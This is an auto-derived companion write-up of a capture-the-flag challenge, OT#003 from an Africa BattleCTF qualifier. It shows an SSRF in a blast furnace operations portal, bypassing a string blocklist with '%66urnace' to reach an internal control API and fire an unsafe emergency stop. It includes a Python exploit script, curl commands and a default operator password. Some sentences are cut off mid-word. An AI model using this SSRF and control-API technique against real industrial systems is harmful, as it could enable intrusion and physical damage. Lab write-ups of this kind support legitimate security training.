# OT#003 — Blast furnace portal: SSRF into an unprotected emergency stop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-372DBF39C7C07955`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: OT003.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT003.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

OT#003 — 136 points. This is a blast furnace remote operations portal, the corporate-facing side of a steel mill's plant network. The furnace's own control system is never reachable directly. Only this web portal is. The portal is an Express application behind openresty. It exposes a login form, a dashboard, and a "sensor integration test tool". The plant network behind it contains the actual furnace controller on an internal Docker network; the intended path is portal → SSRF → internal control API → unsafe process action.

## Concept

OT#003 — 136 points. This is a blast furnace remote operations portal, the corporate-facing side of a steel mill's plant network. The furnace's own control system is never reachable directly. Only this web portal is. The portal is an Express application behind openresty. It exposes a login form, a dashboard, and a "sensor integration test tool". The plant network behind it contains the actual furnace controller on an internal Docker network; the intended path is portal → SSRF → internal control API → unsafe process action.

## Objective

Reproduce the documented solution for OT#003 — Blast furnace portal: SSRF into an unprotected emergency stop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Portal recon
- The SSRF
- Internal network
- The process-safety bug

## Tools

curl, python, file, docker

## Phases

### recon: Portal recon

The portal fingerprints as openresty/{target_ip} with X-Powered-By: Express. The reachable surface is small: The commissioning notes file is the first mistake: Logging in with operator:St33lW0rks!2024 yields a 32-hex sid cookie and access to /dashboard.

**Expected:** Furnace 2 remote portal - commissioning notes
-----------------------------------------------
Default operator account created for initial testing:
  username: operator
  password: <REDACTED_SECRET>
TODO: rotate this before go-live and use SSO instead.
(ticket ORD-4471, still open)

### analysis: The SSRF

The dashboard tool posts to /ops/test-sensor with form fields url, method, and body. The backend fetches the URL with node-fetch and returns {"status":,"body":}. It also attaches X-Session-Id: to the outbound request and hardcodes Content-Type: application/json. The fetcher has a blocklist, but it is a raw-string check: localhost, 127.0.0.1, and the usual private ranges are rejected; any occurrence of the literal string furnace in the URL is rejected. The check is case-sensitive and happens befo

**Expected:** http://FURNACE:4000/status
http://%66urnace:4000/status

### analysis: Internal network

The SSRF reaches a Docker network {target_ip}/24 with three hosts: The furnace API has only two documented routes at first glance: State is scoped to the X-Session-Id header — i.e. per portal login. Logging in again resets the furnace to the baseline state (pressure 92, not vented). That matters for the exploit: the unsafe action must happen while pressure is still high. The portal rate-limits the SSRF tool to 25 requests per session; a fresh login resets the quota.

**Expected:** GET /status
{"temperature":1550,"pressure":92,"vented":false,"ruptured":false}

POST /vent
{"ok":true,"pressure":35,"vented":true}

### analysis: The process-safety bug

POST /vent lowers pressure to 35 and sets vented:true. The emergency shutdown route is not listed anywhere on the portal, but a route-word sweep against the internal API found it: If the furnace is still pressurised when the emergency stop fires, the controller performs an uncontrolled shutdown: GET /status then returns ruptured:true together with the flag. Venting first makes the shutdown safe and the flag never appears — the intended failure is an operator (or attacker) tripping the emergency

**Expected:** POST /emergency_stop
...
{"error":"Uncontrolled shutdown with pressure still high: vessel ruptured."}

### exploitation: Exploit

Equivalent curl reproduction: The flag is static and was reproduced twice from fresh sessions.

```python
import requests

BASE = "http://{target_ip}:6002"

s = requests.Session()
s.post(BASE + "/login",
       data={"username": "operator", "password": "St33lW0rks!2024"},
       allow_redirects=False)

def internal(path, method="GET", body=None):
    data = {"url": "http://%66urnace:4000" + path, "method": method}
    if body is not None:
        data["body"] = body
    return s.post(BASE + "/ops/test-sensor", data=data, timeout=10).text

print("before:", internal("/status"))
print("stop:  ", internal("/emergency_stop", "POST", "{}"))
print("after: ", internal("/status"))
```

**Expected:** before: {"temperature":1550,"pressure":92,"vented":false,"ruptured":false}
stop:   {"error":"Uncontrolled shutdown with pressure still high: vessel ruptured."}
after:  {"temperature":1550,"pressure":92,"vented":false,"ruptured":true,
         "flag":"<REDACTED_FLAG>"}

### exploitation: Exploit (command 2)

Equivalent curl reproduction: The flag is static and was reproduced twice from fresh sessions.

```bash
curl -s -c cj -X POST http://{target_ip}:6002/login \
  --data-urlencode 'username=operator' \
  --data-urlencode 'password=<REDACTED_SECRET>'

curl -s -b cj -X POST http://{target_ip}:6002/ops/test-sensor \
  --data-urlencode 'url=http://%66urnace:4000/emergency_stop' \
  --data-urlencode 'method=POST' \
  --data-urlencode 'body={}'

curl -s -b cj -X POST http://{target_ip}:6002/ops/test-sensor \
  --data-urlencode 'url=http://%66urnace:4000/status' \
  --data-urlencode 'method=GET'
```

**Expected:** before: {"temperature":1550,"pressure":92,"vented":false,"ruptured":false}
stop:   {"error":"Uncontrolled shutdown with pressure still high: vessel ruptured."}
after:  {"temperature":1550,"pressure":92,"vented":false,"ruptured":true,
         "flag":"<REDACTED_FLAG>"}

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `OT003.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT003.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
